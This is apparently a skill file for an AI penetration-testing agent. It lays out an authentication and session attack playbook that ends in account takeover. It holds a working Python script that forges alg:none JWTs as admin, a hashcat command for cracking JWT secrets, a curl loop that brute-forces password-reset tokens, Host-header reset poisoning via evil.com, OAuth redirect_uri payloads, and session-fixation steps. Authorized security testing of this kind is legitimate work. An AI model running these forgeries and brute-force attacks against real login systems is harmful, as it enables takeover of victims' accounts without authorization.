---
name: auth-session
description: Authentication bypass, session management attacks, JWT exploitation, OAuth/OIDC attacks, password-reset flaws, and MFA bypass chains leading to account takeover. Load when testing login, auth, or session flows.
---
# SKILL: auth-session
SCOPE: Authentication bypass, session management attacks, JWT exploitation,
       OAuth/OIDC attacks, password reset flaws, MFA bypass chains → ATO.
Load when testing login flows, session handling, OAuth endpoints, or JWT tokens.

---
## PHASE 0 — SURFACE MAPPING

  Identify all auth surfaces:
  - Login endpoint (POST /login, /api/auth/token, /signin)
  - Password reset flow (/forgot-password, /reset-password?token=)
  - OAuth endpoints (/oauth/authorize, /oauth/callback, /.well-known/openid-configuration)
  - JWT in Authorization header (Bearer), cookie, or response body
  - MFA/2FA step (/verify, /otp, /2fa/verify)
  - Session cookies (look for HttpOnly, Secure, SameSite flags)

---
## § JWT ATTACKS

  Decode any JWT (3 parts, base64url-encoded):
    echo "{{HEADER}}.{{PAYLOAD}}.{{SIG}}" | cut -d. -f2 | base64 -d 2>/dev/null | python3 -m json.tool

  1. **alg:none** (remove signature validation):
     # Forge with no signature:
     python3 -c "
     import base64, json
     h=base64.urlsafe_b64encode(json.dumps({'alg':'none','typ':'JWT'}).encode()).rstrip(b'=').decode()
     p=base64.urlsafe_b64encode(json.dumps({'sub':'admin','role':'admin'}).encode()).rstrip(b'=').decode()
     print(f'{h}.{p}.')
     "

  2. **RS256 → HS256 key confusion** (use public key as HMAC secret):
     # Get public key from /jwks.json or /.well-known/jwks.json
     # Sign with HMAC-SHA256 using public key bytes as the secret

  3. **Weak HMAC secret brute**:
     hashcat -a 0 -m 16500 {{JWT_TOKEN}} /usr/share/wordlists/rockyou.txt

  4. **kid path traversal** (if kid header is a file path):
     # Forge JWT with: {"alg":"HS256","kid":"/dev/null"}
     # Sign with empty string as secret

  5. **JWK injection** (if server accepts public key from token itself):
     # Add "jwk": {your public key} to JWT header
     # Sign with your private key → server trusts your public key

  6. **Psychic Signature — CVE-2022-21449** (ECDSA ES256/384/512 on Java 15–18):
     # Java's ECDSA verifier accepted a signature of (r=0, s=0) as valid → ANY
     # payload verifies against ES256/ES384/ES512 with a BLANK signature.
     # Forge {"alg":"ES256"} + admin payload, set signature = base64url(00..00).
     # Confirm target JVM: Java 15.0.0–15.0.6 / 16 / 17.0.0–17.0.2 / 18 pre-patch.

  7. **jku / x5u header URL** (server fetches the verification key from a URL):
     # Point "jku" (or "x5u") to an attacker-hosted JWKS you control, sign with the
     # matching private key. Only lands if the host is not allow-listed → also test
     # jku SSRF to an internal JWKS. (Automate 1–7 with: jwt_tool <JWT> -M at / -X)

---
## § PASSWORD RESET ATTACKS

  1. **Host Header Injection** → token leaked to attacker:
     POST /forgot-password
     Host: evil.com   # or X-Forwarded-Host: evil.com
     # Reset link points to evil.com/reset?token=... → attacker intercepts

  2. **Predictable / Numeric Token**:
     # Check token entropy: 6 digits = 10^6 = brute in minutes
     # Timestamp-based: generated at request time → try timestamp ± 60s
     for i in $(seq 100000 999999); do curl -s "/reset?token=$i&email=victim@test.com" | grep -i "success"; done

  3. **Token not invalidated after use** / no expiry:
     # Use same reset token twice → if second use works = no invalidation

  4. **Referer leak**:
     # If reset page has third-party resources, token in URL leaks via Referer header

---
## § OAUTH / OIDC ATTACKS

  1. **Missing state parameter** → CSRF account linking:
     # Generate auth URL without state → social engineering victim to click it
     # Victim clicks → their account linked to attacker's OAuth identity

  2. **Open redirect in redirect_uri** → auth code theft:
     # If redirect_uri validation is loose (prefix-only):
     redirect_uri=https://legit.example.com.evil.com/callback
     redirect_uri=https://legit.example.com/callback/../../../evil/path

  3. **PKCE missing** (public client without code verifier):
     # Intercept auth code from URL → exchange without code_verifier

  4. **Scope escalation**:
     # Try adding admin scopes: scope=openid+email+admin+read:all

  5. **Token leakage via Referer** (implicit flow):
     # access_token in URL fragment leaks to embedded resources

---
## § SESSION ATTACKS

  1. **Session fixation** (no session ID regeneration on login):
     # Set arbitrary session ID pre-auth → visit login → check if same ID is now authenticated
     Cookie: session=ATTACKER_CONTROLLED_VALUE

  2. **Session not invalidated on logout / password change**:
     # Save session cookie before logout/password-change
     # Use saved cookie after → if still valid = no server-side invalidation

  3. **Session entropy** (predictable IDs):
     # Collect 10+ session IDs → check for sequential or time-based pattern
     # Short IDs (< 128 bits) → brute force online

---
## ATO CHAIN EXAMPLES

  Password reset poisoning → admin token → admin ATO
  JWT alg:none → forge admin JWT → admin panel access
  Missing state → CSRF account link → login as victim via social login
  MFA skip → POST /verify bypassed → full session → ATO

---
## ROUTING
  bypass needed      → bypass-evasion/SKILL.md
  rate limit on auth → bypass-evasion/SKILL.md (§ RATE LIMIT BYPASS)
  AD domain SSO      → active-directory/SKILL.md
  findings ready     → finding-qualification/SKILL.md
